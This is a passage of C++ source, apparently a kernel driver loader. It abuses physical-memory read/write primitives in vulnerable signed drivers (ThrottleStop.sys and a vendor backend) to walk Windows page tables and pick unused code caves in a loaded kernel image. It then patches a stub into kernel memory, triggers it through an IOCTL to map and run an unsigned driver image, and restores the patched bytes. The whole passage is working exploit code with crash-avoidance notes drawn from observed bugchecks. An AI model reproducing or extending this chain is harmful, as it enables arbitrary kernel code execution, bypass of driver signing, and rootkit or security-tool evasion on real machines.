                snprintf(line, sizeof(line),
                         "io base 0x%llX stubVa 0x%llX pte base 0x%llX",
                         (unsigned long long)ioBase,
                         (unsigned long long)stubVa,
                         (unsigned long long)pteBase);
                log(line);
            }

            // reference walk: ntoskrnl's own base page. The KUSD gate can
            // fluke (it checks one fixed qword); the kernel base page is
            // definitely mapped - a not-present here means pteBase itself
            // is garbage (wrong offsets for this boot) and no reload can
            // fix it. Terminal, with values.
            {
                const uint64_t ntPteVa =
                    pteBase + (((ntBase >> 12) & 0xFFFFFFFFFull) * 8);
                uint64_t ntPte = 0;
                const bool ntRead = ReadU64(reader, ntPteVa, ntPte);
                if (!ntRead || (ntPte & 1ull) == 0)
                {
                    reader.Release();
                    char line[288];
                    snprintf(line, sizeof(line),
                             "PTE base sanity failed: ntoskrnl base 0x%llX "
                             "pte@0x%llX %s (value 0x%016llX, pte base "
                             "0x%llX) - offsets do not match this boot; "
                             "regenerate on this machine",
                             (unsigned long long)ntBase,
                             (unsigned long long)ntPteVa,
                             ntRead ? "not present" : "read failed",
                             (unsigned long long)ntPte,
                             (unsigned long long)pteBase);
                    placementErr = line;
                    break;
                }
            }

            // boot-image draw survey (READ-ONLY, attempt 1): where do
            // BOOT-loaded images sit physically? If even nt/hal/ci base
            // pages draw high, a boot-start posture for the backend cannot
            // buy <4GB pages either; if they draw low, it can.
            if (attempt == 1)
            {
                const char* names[3] = {"hal.dll", "ci.dll", "clipsp.sys"};
                std::vector<ModuleInfo> bm;
                env.QueryModules(bm);
                for (int n = -1; n < 3; ++n)   // -1 = ntoskrnl
                {
                    uint64_t base = ntBase;
                    const char* name = "ntoskrnl.exe";
                    if (n >= 0)
                    {
                        name = names[n];
                        base = 0;
                        for (const auto& m : bm)
                            if (m.base != 0 &&
                                Lower(LeafOf(m.path)) == name)
                            {
                                base = m.base;
                                break;
                            }
                    }
                    if (!base)
                        continue;
                    const uint64_t pteVa =
                        pteBase + ((base >> 12) & 0xFFFFFFFFFull) * 8;
                    uint64_t pte = 0;
                    if (!ReadU64(reader, pteVa, pte) || !(pte & 1ull))
                        continue;
                    const uint64_t pfn = (pte >> 12) & 0x000FFFFFFFFFFull;
                    char line[112];
                    snprintf(line, sizeof(line),
                             "boot draw: %s base 0x%llX pfn 0x%llX%s",
                             name, (unsigned long long)base,
                             (unsigned long long)pfn,
                             pfn <= kMaxStagingPfn ? " (<4GB)" : "");
                    log(line);
                }
            }

            // PT-page survey (READ-ONLY, attempt 1): the op3 wire is u32,
            // but if one of OUR page-table pages itself drew <4GB, op3 can
            // edit our OWN PTEs - alias any high physical page (e.g. the
            // stub page at 27GB) into user space and write the patch
            // through the view. The self-map PTE-of-the-PTE read yields
            // each PT page's physical address; this only counts and logs.
            if (attempt == 1)
            {
                uint32_t scanned = 0, below = 0;
                uint64_t minPa = ~0ull;
                uint64_t lastPtVa = 0;
                const auto survey = [&](uint8_t* view)
                {
                    if (!view)
                        return;
                    const uint64_t va = reinterpret_cast<uint64_t>(view);
                    const uint64_t pteVa =
                        pteBase + ((va >> 12) & 0xFFFFFFFFFull) * 8;
                    const uint64_t ptVa = pteVa & ~0xFFFull;
                    if (ptVa == lastPtVa)
                        return;   // same PT page as the previous view
                    lastPtVa = ptVa;
                    const uint64_t pte2Va =
                        pteBase + ((ptVa >> 12) & 0xFFFFFFFFFull) * 8;
                    uint64_t pte2 = 0;
                    if (ReadU64(reader, pte2Va, pte2) && (pte2 & 1ull))
                    {
                        const uint64_t ptPa =
                            (pte2 >> 12) & 0x000FFFFFFFFFFull;
                        ++scanned;
                        if (ptPa < minPa)
                            minPa = ptPa;
                        if (ptPa <= kMaxStagingPfn)
                            ++below;
                    }
                };
                for (const auto& p : staging.Pages())
                    survey(p.view);
                survey(scratchView);
                char line[112];
                snprintf(line, sizeof(line),
                         "pt survey: %u PT pages, min pa 0x%llX, "
                         "below-4GB %u",
                         scanned,
                         minPa == ~0ull ? 0ull : minPa,
                         below);
                log(line);
            }

            // host pick: policy-dead candidates (top 8, largest first),
            // then the residency filter. Image pages are DEMAND-PAGED: a
            // cold cave page has a ZERO PTE until first access (main PC:
            // the old largest-first pick at rva 0xE134C walked pte 0x0 on
            // every fresh load), and faulting it in via op6 can bugcheck
            // inside the un-auditable vendor read path. Self-map PTE
            // reads are the only safe probe - PTE pages never leave RAM -
            // so candidates are WALKED, not touched: the first candidate
            // whose PTE is present wins.
            struct HostCand
            {
                const CaveLedger::Host* h;
                uint32_t                size;
            };
            HostCand cands[8];
            size_t candCount = 0;
            for (const auto& h : ledger.hosts)
            {
                if (h.relocDirty || h.foreignOverflow)
                    continue;
                bool policy = false;
                for (size_t k = 0; k < sizeof(kEngineUnusedHosts) /
                                             sizeof(kEngineUnusedHosts[0]);
                     ++k)
                    if (kEngineUnusedHosts[k] >= h.begin &&
                        kEngineUnusedHosts[k] < h.end)
                        policy = true;
                if (!policy)
                    continue;
                bool dead = true;
                for (uint32_t f = 0; f < h.foreignCount && dead; ++f)
                {
                    bool srcDead = false;
                    for (const auto& h2 : ledger.hosts)
                        for (size_t k = 0;
                             k < sizeof(kEngineUnusedHosts) /
                                     sizeof(kEngineUnusedHosts[0]);
                             ++k)
                            if (kEngineUnusedHosts[k] >= h2.begin &&
                                kEngineUnusedHosts[k] < h2.end &&
                                h.foreign[f] >= h2.begin &&
                                h.foreign[f] < h2.end)
                                srcDead = true;
                    if (!srcDead)
                        dead = false;
                }
                if (!dead)
                    continue;
                const uint32_t sz = h.end - h.begin;
                size_t pos = 0;
                while (pos < candCount && cands[pos].size >= sz)
                    ++pos;
                if (pos < 8)
                {
                    if (candCount < 8)
                        ++candCount;
                    for (size_t m = candCount - 1; m > pos; --m)
                        cands[m] = cands[m - 1];
                    cands[pos] = HostCand{&h, sz};
                }
            }
            if (candCount == 0)
            {
                placementErr = "no policy-dead host";
                break;
            }

            std::string d1, hostDiag;
            const bool ok1 =
                tsWriteLeg
                    ? PfnOfAny(reader, pteBase, stubVa, stubPfn, d1)
                    : PfnOf(reader, pteBase, stubVa, stubPfn, d1);
            const CaveLedger::Host* hostPick = nullptr;
            if (ok1)
            {
                for (size_t c = 0; c < candCount && !hostPick; ++c)
                {
                    uint32_t pfn = 0;
                    std::string d;
                    const bool ok2 =
                        tsWriteLeg
                            ? PfnOfAny(reader, pteBase,
                                       ioBase + cands[c].h->begin, pfn,
                                       d)
                            : PfnOf(reader, pteBase,
                                    ioBase + cands[c].h->begin, pfn, d);
                    if (ok2)
                    {
                        hostPick = cands[c].h;
                        cavePfn = pfn;
                    }
                    else
                        hostDiag = d;
                }
            }
            const uint32_t slots[5] = {kIatMapRva, kIatUnmapRva,
                                       kIatSpecifyRva, kIatFreeRva,
                                       kIatGetPhysRva};
            uint64_t* dst[5] = {&mapFn, &unmapFn, &specifyFn, &freeFn,
                                &getPhysFn};
            bool fnsOk = hostPick != nullptr;
            for (int i = 0; i < 5 && fnsOk; ++i)
            {
                if (!ReadU64(reader, ioBase + slots[i], *dst[i]) ||
                    (*dst[i] & 0xFFFF800000000000ull) !=
                        0xFFFF800000000000ull)
                    fnsOk = false;
            }
            reader.Release();

            // per-attempt draw record: whether reloads actually re-roll
            // the physical placement (vs the same draw every cycle) is
            // the open question behind the <4GB lottery
            if (!ok1)
            {
                char head[40];
                snprintf(head, sizeof(head), "attempt %u: stub walk: ",
                         attempt);
                log((std::string(head) + d1).c_str());
            }
            else if (!hostPick)
            {
                char head[64];
                snprintf(head, sizeof(head),
                         "attempt %u: host walk (top rva 0x%X): ", attempt,
                         (unsigned)cands[0].h->begin);
                log((std::string(head) + hostDiag).c_str());
            }

            if (!ok1)
            {
                // not-present = the cold-image class (the stub page is
                // cold before the first 0x22E000 fire; a pre-fire warmer
                // is the open item). large-page is terminal.
                placementErr = "pfn walk failed: " + d1;
                if (d1.find("large-page") != std::string::npos)
                    break;

                // Sequential-walker detection: consecutive <4GB refusals
                // with CLOSE PFNs mean the loader hands image pages out
                // monotonically (observed: exactly +0x12 PFNs per reload)
                // - every reload marches further from 4GB, so retrying
                // cannot re-roll it. Name the remedy and stop.
                const bool wire =
                    d1.find("<4GB wire") != std::string::npos;
                if (wire && prevWire && prevWirePfn != 0)
                {
                    const uint32_t delta = prevWirePfn > stubPfn
                                               ? prevWirePfn - stubPfn
                                               : stubPfn - prevWirePfn;
                    if (delta < 0x10000)
                    {
                        char line[192];
                        snprintf(line, sizeof(line),
                                 "sequential <4GB draws (pfn 0x%X -> "
                                 "0x%X): image pages draw from the "
                                 "high zone by policy - op3-to-image "
                                 "is unavailable on this machine",
                                 prevWirePfn, stubPfn);
                        placementErr = line;
                        log(line);
                        break;
                    }
                }
                prevWire = wire;
                prevWirePfn = wire ? stubPfn : 0;
                continue; // reload and re-draw
            }
            if (!hostPick)
            {
                // Terminal: every candidate page is cold (zero PTE) and a
                // reload re-loads the image fresh - residency cannot be
                // fixed by retrying.
                char line[320];
                snprintf(line, sizeof(line),
                         "no resident policy-dead host (top candidate rva "
                         "0x%X: %s)",
                         (unsigned)cands[0].h->begin, hostDiag.c_str());
                placementErr = line;
                break;
            }
            if (!fnsOk)
            {
                placementErr = "IAT slot reads failed";
                break;
            }
            hostRvaPick = hostPick->begin;
            placementOk = true;
            {
                char line[192];
                snprintf(line, sizeof(line),
                         "pfns: window 0x%X host 0x%X (rva 0x%X) "
                         "pte 0x%llX (attempt %u)",
                         stubPfn, cavePfn, (unsigned)hostPick->begin,
                         (unsigned long long)pteBase, attempt);
                log(line);
            }
        }
        if (!placementOk)
        {
            std::string rel;
            staging.FullRelease(rel);
            scratch.FullRelease(rel);
            finalTeardown();
            return fail(placementErr.empty()
                            ? "placement retry exhausted"
                            : ("placement failed: " + placementErr));
        }
        {
            char line[96];
            snprintf(line, sizeof(line), "stubVa 0x%llX",
                     (unsigned long long)stubVa);
            log(line);
        }

        // ---- stage-1 plan + patch + full readback -----------------------------
        Stage1Plan s1;
        {
            PayloadParams pp;
            pp.stubVa = stubVa;
            pp.caveRva = hostRvaPick; // explicit: residency-filtered pick
            pp.scratchPa = scratch.Pages()[0].Pa();
            pp.pageCount = uint32_t(staging.Count());
            pp.lenBytes = uint32_t(staging.Count()) * 0x1000;
            pp.entryRva = plan.entryRva;
            pp.drObjRva = plan.drObjRva;
            pp.regPathUStrRva = plan.regPathUStrRva;
            pp.freeAfterEntry = !plan.keepImageResident;
            pp.mapFn = mapFn;
            pp.unmapFn = unmapFn;
            pp.specifyFn = specifyFn;
            pp.freeFn = freeFn;
            pp.getPhysFn = getPhysFn;
            std::vector<uint64_t> stagedPas;
            for (const auto& p : staging.Pages())
                stagedPas.push_back(p.Pa());
            pp.stagedPa = stagedPas.data();
            pp.stagedCount = stagedPas.size();
            if (!ExecPrime::PlanStage1(ioBytes, ledger, stubVa, stubPfn,
                                       cavePfn, kEngineUnusedHosts,
                                       sizeof(kEngineUnusedHosts) /
                                           sizeof(kEngineUnusedHosts[0]),
                                       pp, s1, diag, tsWriteLeg))
            {
                std::string rel;
                staging.FullRelease(rel);
                scratch.FullRelease(rel);
                backend.Close();
                finalTeardown();
                return fail("stage1 refused: " + diag);
            }
        }
        // Verify-time reader: created on first use (AWE draw, TS-window
        // fallback) and reused for every span - the placement loop's
        // reader is out of scope by the patch phase.
        std::unique_ptr<KernelReader> vReader;
        auto verifySpan = [&](uint32_t rva, uint8_t* out,
                              uint32_t n) -> bool
        {
            if (!vReader)
            {
                std::string vd;
                vReader = std::make_unique<KernelReader>();
                if (!vReader->Init(backend, cfg.acquireAttempts, vd) &&
                    !(tsWriteLeg &&
                      vReader->InitTS(backend, tsBackend,
                                      kTsReaderWindowPa, vd)))
                {
                    vReader.reset();
                    return false;
                }
            }
            return vReader->Read(ioBase + rva, out, n);
        };
        auto sendRows = [&](const std::vector<StagingOp>& rows) -> bool
        {
            // Batched: consecutive rows targeting consecutive PAs are
            // coalesced into single width-capped TS writes. The per-ioctl
            // path allocates/frees a contiguous transfer buffer inside
            // ThrottleStop.sys, and thousands of per-BYTE ioctls drove
            // that allocator until its unload double-free surfaced (0x19,
            // dump 103026-6562). 8x fewer transfers = 8x less churn.
            size_t k = 0;
            while (k < rows.size())
            {
                if (tsWriteLeg && rows[k].pa > 0xFFFFFFFFu)
                {
                    size_t run = 1;
                    while (k + run < rows.size() && run < 8 &&
                           rows[k + run].pa > 0xFFFFFFFFu &&
                           rows[k + run].pa == rows[k].pa + run)
                        ++run;
                    uint8_t buf[8];
                    for (size_t j = 0; j < run; ++j)
                        buf[j] = rows[k + j].value;
                    if (!tsBackend.PhysWrite(rows[k].pa, buf,
                                             uint32_t(run)))
                    {
                        char line[128];
                        snprintf(line, sizeof(line),
                                 "ts write failed at PA 0x%llX (row "
                                 "%zu/%zu, run %zu)",
                                 (unsigned long long)rows[k].pa, k,
                                 rows.size(), run);
                        log(line);
                        return false;
                    }
                    k += run;
                    continue;
                }
                ++k;
            }
            // op3-batch everything <=4GB (and all rows when no TS leg)
            for (size_t base = 0; base < rows.size(); base += 255)
            {
                const size_t n = rows.size() - base < size_t(255)
                                     ? rows.size() - base
                                     : size_t(255);
                std::vector<OpData> ops;
                ops.reserve(n);
                for (size_t k = 0; k < n; ++k)
                {
                    if (tsWriteLeg &&
                        rows[base + k].pa > 0xFFFFFFFFu)
                        continue; // already sent via TS above
                    OpData op{};
                    op.op = 3;
                    op.mode = uint8_t(MemMode::Write);
                    op.addr = uint32_t(rows[base + k].pa); // low rows only (routing above)
                    op.u.value = rows[base + k].value;
                    ops.push_back(op);
                }
                if (!ops.empty() && !backend.SendBatch(ops))
                {
                    char line[128];
                    snprintf(line, sizeof(line),
                             "op3 WRITE batch failed (%zu rows, "
                             "first PA 0x%X)",
                             ops.size(), ops.empty() ? 0 : ops[0].addr);
                    log(line);
                    return false;
                }
            }
            return true;
        };
        auto verifyRows = [&](const std::vector<StagingOp>& rows) -> bool
        {
            // Batched readback. Per-byte TS PhysRead ioctls drove
            // ThrottleStop's per-transfer allocator until its internal
            // double-free surfaced mid-session (0x19_0x22, dump
            // 103026-6843: dl_ts_leg loaded, crash while both legs were
            // up - NOT at teardown). Rows carry their image RVA
            // (layoutRva), so each maximal run of consecutive >4GB rows
            // is verified with ONE reader call (one op6 span copy + one
            // TS read of the window) instead of one ioctl per byte.
            size_t k = 0;
            while (k < rows.size())
            {
                if (tsWriteLeg && rows[k].pa > 0xFFFFFFFFu)
                {
                    size_t run = 1;
                    while (k + run < rows.size() && run < 0x400 &&
                           rows[k + run].pa > 0xFFFFFFFFu &&
                           rows[k + run].pa == rows[k].pa + run &&
                           rows[k + run].layoutRva ==
                               rows[k].layoutRva + uint32_t(run))
                        ++run;
                    uint8_t got[0x400];
                    if (!verifySpan(rows[k].layoutRva, got, uint32_t(run)))
                    {
                        char line[128];
                        snprintf(line, sizeof(line),
                                 "verify span read failed at RVA 0x%X "
                                 "(row %zu/%zu, run %zu)",
                                 rows[k].layoutRva, k, rows.size(), run);
                        log(line);
                        return false;
                    }
                    for (size_t j = 0; j < run; ++j)
                        if (got[j] != rows[k + j].value)
                        {
                            char line[144];
                            snprintf(line, sizeof(line),
                                     "ts MISMATCH at PA 0x%llX: wrote "
                                     "%02X read %02X (row %zu/%zu)",
                                     (unsigned long long)(rows[k + j].pa),
                                     rows[k + j].value, got[j], k + j,
                                     rows.size());
                            log(line);
                            return false;
                        }
                    k += run;
                    continue;
                }
                ++k;
            }
            for (size_t base = 0; base < rows.size(); base += 255)
            {
                const size_t n = rows.size() - base < size_t(255)
                                     ? rows.size() - base
                                     : size_t(255);
                std::vector<OpData> ops;
                ops.reserve(n);
                for (size_t k = 0; k < n; ++k)
                {
                    if (tsWriteLeg &&
                        rows[base + k].pa > 0xFFFFFFFFu)
                        continue; // verified via TS above
                    OpData op{};
                    op.op = 3;
                    op.mode = uint8_t(MemMode::Read);
                    op.addr = uint32_t(rows[base + k].pa); // low rows only (routing above)
                    op.u.value = rows[base + k].value;
                    ops.push_back(op);
                }
                if (!ops.empty() && !backend.SendBatch(ops))
                {
                    char line[128];
                    snprintf(line, sizeof(line),
                             "op3 READ batch failed (%zu rows, first "
                             "PA 0x%X)",
                             ops.size(), ops.empty() ? 0 : ops[0].addr);
                    log(line);
                    return false;
                }
                for (size_t k = 0; k < n; ++k)
                    if (!(tsWriteLeg &&
                          rows[base + k].pa > 0xFFFFFFFFu) &&
                        ops[k].u.value != rows[base + k].value)
                    {
                        char line[144];
                        snprintf(line, sizeof(line),
                                 "op3 MISMATCH at PA 0x%llX: wrote "
                                 "%02X read %02X",
                                 (unsigned long long)rows[base + k].pa,
                                 rows[base + k].value, ops[k].u.value);
                        log(line);
                        return false;
                    }
            }
            return true;
        };
        // Patch with one full retry: a bad physical draw can make the
        // TS write path fail deterministically on particular pages
        // (observed: identical mechanics succeed one draw, fail the
        // next - the MmMapIoSpace-on-RAM class from the TS audit). A
        // retry rewrites every row; a transient failure heals, a
        // deterministic one fails twice with the PA logged.
        bool patchOk = false;
        for (int pass = 0; pass < 2 && !patchOk; ++pass)
        {
            if (pass > 0)
                log("patch retry (full rewrite)");
            patchOk = sendRows(s1.patchOps) &&
                      verifyRows(s1.patchOps);
        }
        if (!patchOk)
        {
            sendRows(s1.restoreOps);
            std::string rel;
            staging.FullRelease(rel);
            scratch.FullRelease(rel);
            backend.Close();
            finalTeardown();
            res.windowRestored = false; // best effort above
            return fail("patch/verify failed");
        }
        log("patched + verified");
        // Coherence check: the TS write+readback pair both use the
        // uncached alias (they agree with each other and with RAM);
        // the EXECUTING CPU sees the kernel VA. If op6 reads the
        // ORIGINAL bytes here, the patch lives in RAM but the hot
        // dispatch page never lost its cached lines - the fire runs
        // old code (fire1 returns the original handler's stack
        // garbage, e.g. 0xFF9CCDC0 = a user-VA fragment).
        {
            uint8_t vaView[8] = {};
            {
                KernelReader rdr2;
                std::string rd2;
                const bool okr2 =
                    rdr2.Init(backend, cfg.acquireAttempts, rd2) ||
                    (tsWriteLeg &&
                     rdr2.InitTS(backend, tsBackend,
                                 kTsReaderWindowPa, rd2));
                if (okr2)
                    rdr2.Read(stubVa, vaView, 8);
            }
            uint8_t physView[8] = {};
            if (tsWriteLeg)
                tsBackend.PhysRead((uint64_t(stubPfn) << 12) +
                                       (stubVa & 0xFFF),
                                   physView, 8);
            char line[128];
            snprintf(line, sizeof(line),
                     "coherence: va %02X%02X%02X%02X phys %02X%02X%02X%02X",
                     vaView[3], vaView[2], vaView[1], vaView[0],
                     physView[3], physView[2], physView[1], physView[0]);
            log(line);
        }

        // ---- fire1 -------------------------------------------------------------
        auto fire = [&]() -> uint32_t
        {
            auto r = backend.RawIoctl(0x22E000, std::vector<uint8_t>(8, 0), 8);
            return r.status;
        };
        const uint32_t st1 = fire();
        StagingPages::FlushViewStore(scratchView, kStagingPage);
        uint64_t execBase = 0;
        memcpy(&execBase, scratchView + 0x08, 8);
        if (st1 != 0 || execBase == 0)
        {
            sendRows(s1.restoreOps);
            std::string rel;
            staging.FullRelease(rel);
            scratch.FullRelease(rel);
            backend.Close();
            finalTeardown();
            return fail("fire1 failed (status 0x" + std::to_string(st1) +
                        ", base 0)");
        }
        res.mapped = true;
        res.execBase = execBase;
        {
            char line[96];
            snprintf(line, sizeof(line), "fire1 ok, exec base 0x%llX",
                     (unsigned long long)execBase);
            log(line);
        }

        // ---- stage2: delta + fills through the views -----------------------------
        Stage2Plan s2;
        if (!ExecPrime::PlanStage2(cfg.subjectImage, execBase, content,
                                   staging.Pages(), s2, diag))
        {
            sendRows(s1.restoreOps);
            std::string rel;
            staging.FullRelease(rel);
            scratch.FullRelease(rel);
            backend.Close();
            finalTeardown();
            return fail("stage2 refused: " + diag);
        }
        for (const auto& op : s2.writeOps)
            staging.Pages()[op.layoutRva >> 12].view[op.layoutRva & 0xFFF] =
                op.value;
        for (const auto& p : staging.Pages())
            StagingPages::FlushViewStore(p.view, kStagingPage);

        // ---- fire2: the entry ------------------------------------------------------
        scratchView[0] = 1;
        StagingPages::FlushViewStore(scratchView, kStagingPage);
        const uint32_t st2 = fire();
        res.entryStatus = long(st2);
        res.entered = true;
        {
            char line[96];
            snprintf(line, sizeof(line), "fire2 entry status 0x%08X", st2);
            log(line);
        }

        // ---- restore + release ------------------------------------------------------
        const bool restored = sendRows(s1.restoreOps) &&
                              verifyRows(s1.restoreOps);
        res.windowRestored = restored;
        {
            std::string rel;
            scratch.FullRelease(rel);
            staging.FullRelease(rel);
        }
        backend.Close();
        finalTeardown();
        if (!restored)
        {
            res.error = "window restore failed";
            return res;
        }
        return res;
    }
} // namespace dl
